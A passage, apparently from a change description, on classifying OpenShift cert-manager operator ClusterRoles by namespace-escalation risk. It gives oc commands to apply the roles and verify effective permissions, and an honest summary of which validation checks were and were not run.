The existing 39 YAML files carry the proposed labels; optional grants above are documentation examples, not additional automatically aggregated resources. Review other installed aggregation roles too: adding these labels does not remove already-installed grants from the operator bundle or from unrelated roles. In particular, existing upstream cert-manager aggregation can already grant writes to some of these APIs. This change by itself does not revoke those permissions.


```sh
# Cluster-admin: apply this directory's reviewed roles only after review.
oc apply -R -f static-cluster-roles/openshift-cert-manager-operator
oc get clusterroles -l security.openshift.io/namespace-escalation=Safe
oc get clusterroles -l security.openshift.io/namespace-escalation=Escalating
oc get clusterroles -l security.openshift.io/namespace-escalation=IndeterminantEscalating
# Check effective permissions, including grants from every other binding/role.
oc auth can-i get certificates.cert-manager.io -n tenant-a --as=alice
oc auth can-i get certificates.cert-manager.io -n victim --as=alice
oc auth can-i create istiocsrs.operator.openshift.io -n tenant-a --as=alice
oc auth can-i get clusterissuers.cert-manager.io --as=alice
oc get clusterrole admin edit view -o yaml
```


Local validation checks all 39 manifests parse as ClusterRoles; original role names/rules are unchanged; every role has exactly one allowed classification; only the eight Safe roles aggregate; each Safe reader targets admin/edit/view; inventory counts match files. Documentation YAML examples are parsed separately. These checks verify the proposed artifacts, not runtime exploit success. No cluster authorization test, controller end-to-end test, external receiver test or issuance test was executed.
